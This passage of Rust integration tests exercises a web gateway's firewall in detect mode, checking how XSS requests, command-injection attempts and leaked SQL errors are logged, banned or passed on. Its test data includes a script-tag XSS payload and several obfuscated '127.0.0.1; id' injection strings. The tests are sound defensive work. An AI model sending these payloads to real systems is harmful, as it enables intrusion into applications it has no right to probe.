        assert_eq!(pg["action"], "block", "{l}");
        assert_eq!(pg["layer"], "behaviour", "{l}");
        assert_eq!(pg["enforced"], false, "{l}");
        assert_eq!(pg["mode"], "detect", "{l}");
        assert_eq!(l["http"]["status"], 200, "{l}");
        assert!(
            !reasons_of(l)
                .iter()
                .any(|r| r.starts_with("detect_layers:")),
            "as detect mode writes it: {l}"
        );
    }
    // the third would-be block reaches the threshold: noted, and nothing is banned
    let noted: Vec<bool> = (shop.iter())
        .map(|l| reasons_of(l).contains(&"would ban for 300s".to_string()))
        .collect();
    assert_eq!(noted, [false, false, true], "{lines:?}");
    let waf = line_of(&lines, xss);
    let pg = &waf["pattern_guard"];
    assert_eq!(pg["action"], "block", "{waf}");
    assert_eq!(pg["layer"], "waf", "{waf}");
    assert_eq!(pg["enforced"], true, "{waf}");
    assert_eq!(pg["mode"], "prevent", "{waf}");
    assert_eq!(waf["http"]["status"], 403, "{waf}");
    let reasons = reasons_of(waf);
    assert!(
        reasons.iter().any(|r| r.starts_with("waf:xss")),
        "{reasons:?}"
    );
    assert!(
        reasons.contains(&"detect_layers: behaviour would block".to_string()),
        "the engine's would-be block, noted: {reasons:?}"
    );

    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        !bans.contains("203.0.113.80") && !bans.contains("203.0.113.81"),
        "{bans}"
    );
    let r = send(gw.addr, "GET", "/shop", &[visitor], "").await;
    assert_eq!(r.status, StatusCode::OK, "not banned");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert_eq!(metric_value(&m, "pattern_guard_would_mitigate_total"), 4);
    assert_eq!(
        metric_value(&m, "pattern_guard_blocked_total{layer=\"waf\"}"),
        1,
        "{m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// With `waf` watched, attacks reach the application and are logged as detect mode logs
/// them; repeated ones, near-duplicates included, never ban the client.
#[tokio::test]
async fn detect_layers_waf_forwards_attacks_logs_them_and_bans_no_one() {
    // a quiet engine: allows every request (risk 0 below the default allow_below)
    let (gw, log, dir) = watching_gateway("waf", "\"waf\"", "", "").await;
    let scanner = ("x-forwarded-for", "203.0.113.82");
    let xss = "/s?q=%3Cscript%3Ealert(1)%3C/script%3E";
    for _ in 0..5 {
        let r = send(gw.addr, "GET", xss, &[scanner], "").await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        assert!(r.body.starts_with("upstream GET /s?q="), "{}", r.body);
    }
    let r = send(gw.addr, "GET", "/shop", &[scanner], "").await;
    assert_eq!(r.status, StatusCode::OK, "not banned");

    // (the clean request is allowed, so it is not logged)
    let lines = log_lines(&log, 5).await;
    assert_eq!(lines.len(), 5, "{lines:?}");
    for l in &lines {
        let pg = &l["pattern_guard"];
        assert_eq!(pg["action"], "block", "{l}");
        assert_eq!(pg["layer"], "waf", "{l}");
        assert_eq!(pg["enforced"], false, "{l}");
        assert_eq!(pg["mode"], "detect", "{l}");
        assert_eq!(pg["waf"][0]["class"], "xss", "{l}");
        assert_eq!(l["http"]["status"], 200, "{l}");
    }
    let noted: Vec<bool> = (lines.iter())
        .map(|l| reasons_of(l).contains(&"would ban for 300s".to_string()))
        .collect();
    // the third block; the two after it fall inside the ban it would have made
    assert_eq!(noted, [false, false, true, false, false], "{lines:?}");

    // a client iterating on a payload: the near-duplicate ban is only noted too
    let attacker = "203.0.113.83";
    let form = [
        ("content-type", "application/x-www-form-urlencoded"),
        ("x-forwarded-for", attacker),
    ];
    let mut hosts = vec!["127.0.0.1; id".to_string(), "127.0.0.1; i\\d".to_string()];
    hosts.extend([9, 8, 7, 6, 5].map(|n| format!("127.0.0.1; i${n}d")));
    for host in &hosts {
        let body = format!("host={}", form_value(host));
        let r = send(gw.addr, "POST", "/tools/ping", &form, &body).await;
        assert_eq!(r.status, StatusCode::OK, "{host}: {}", r.body);
    }
    let lines = log_lines_where(&log, 1, |l| {
        reasons_of(l).contains(&"near-duplicates: would ban".to_string())
    })
    .await;
    let ping = (lines.iter())
        .filter(|l| l["http"]["url"] == "/tools/ping")
        .collect::<Vec<_>>();
    assert!(
        ping.iter().all(|l| l["pattern_guard"]["enforced"] == false
            && l["pattern_guard"]["layer"] == "waf"
            && l["http"]["status"] == 200),
        "{ping:?}"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert_eq!(
        metric_value(&m, "pattern_guard_near_duplicates_total{result=\"ban\"}"),
        1,
        "{m}"
    );
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        !bans.contains("203.0.113.82") && !bans.contains(attacker),
        "{bans}"
    );
    let r = send(gw.addr, "GET", "/shop", &[form[1]], "").await;
    assert_eq!(r.status, StatusCode::OK, "not banned");
    let _ = std::fs::remove_dir_all(&dir);

    // the other layers are still enforced: a terminal rule blocks
    let rule = "[[rules]]\nname = \"no admin\"\npath = \"/admin\"\naction = \"block\"\n";
    let (gw, _log, dir) = watching_gateway("waf_rule", "\"waf\"", "", rule).await;
    let r = send(gw.addr, "GET", "/admin", &[scanner], "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let _ = std::fs::remove_dir_all(&dir);
}

/// With `data_leak` watched, a leaking answer is passed on: alone, it is logged as detect
/// mode logs a leak; next to an enforced decision, the line shows that one and notes it.
#[tokio::test]
async fn detect_layers_data_leak_passes_the_answer_on_and_logs_it() {
    let extra = "[response_inspection]\nenabled = true\nmax_bytes = 4096\n\
                 [[rules]]\nname = \"slow leak\"\npath = \"/leakslow\"\naction = \"delay\"\n";
    let (gw, log, dir) = watching_gateway("leak", "\"data_leak\"", "", extra).await;
    let client = ("x-forwarded-for", "203.0.113.84");
    let r = send(gw.addr, "GET", "/leak", &[client], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.body.contains("SQL syntax"), "passed on: {}", r.body);
    let r = send(gw.addr, "GET", "/leakslow", &[client], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.body.contains("SQL syntax"), "passed on: {}", r.body);

    let lines = log_lines(&log, 2).await;
    let alone = line_of(&lines, "/leak");
    let pg = &alone["pattern_guard"];
    assert_eq!(pg["action"], "allow", "{alone}");
    assert_eq!(pg["enforced"], false, "{alone}");
    assert_eq!(pg["mode"], "detect", "{alone}");
    let reasons = reasons_of(alone);
    assert!(
        reasons.iter().any(|r| r.starts_with("data_leak:")),
        "{reasons:?}"
    );
    assert!(
        !reasons.iter().any(|r| r.starts_with("detect_layers:")),
        "{reasons:?}"
    );
    let delayed = line_of(&lines, "/leakslow");
    let pg = &delayed["pattern_guard"];
    assert_eq!(pg["action"], "delay", "{delayed}");
    assert_eq!(pg["layer"], "rule", "{delayed}");
    assert_eq!(pg["enforced"], true, "{delayed}");
    let reasons = reasons_of(delayed);
    assert!(
        reasons.iter().any(|r| r.starts_with("data_leak:"))
            && reasons.contains(&"detect_layers: data_leak would block".to_string()),
        "{reasons:?}"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        !m.contains("pattern_guard_blocked_total{layer=\"data_leak\"}"),
        "no leak block: {m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}
